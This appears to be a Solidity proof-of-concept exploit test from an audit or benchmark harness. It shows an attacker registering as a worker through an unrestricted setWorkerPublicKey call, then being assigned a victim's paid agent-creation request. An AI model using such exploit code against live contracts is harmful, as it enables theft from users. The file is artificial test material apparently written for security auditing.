// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L10_r1 is ExhibitHarness {
    address attacker = vm.addr(0xA11CE);
    address victim = vm.addr(0xB0B);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _registerAttacker() private {
        bytes memory data = abi.encodeWithSignature("setWorkerPublicKey(bytes)", bytes("fakekey"));
        bool ok = _bypass("anyoneRegistersWorker", address(blueprint), data);
        assertTrue(ok, "bypass failed: setWorkerPublicKey should be restricted");
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(bytes("fakekey"));
    }

    function _getWorker(bytes32 requestID) private view returns (address worker) {
        (bool success, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(success, "staticcall failed");
        (, worker) = abi.decode(ret, (uint8, address));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_mistake", 1);

        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _registerAttacker();

        bytes memory key = blueprint.getWorkerPublicKey(attacker);
        assertEq(key, bytes("fakekey"), "attacker key not registered");

        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(pid, proposal, attacker, url, address(mockToken));

        assertEq(mockToken.balanceOf(victim), 900e18, "victim did not lose fee");
        address worker = _getWorker(requestID);
        assertEq(worker, attacker, "worker not attacker");
    }
}
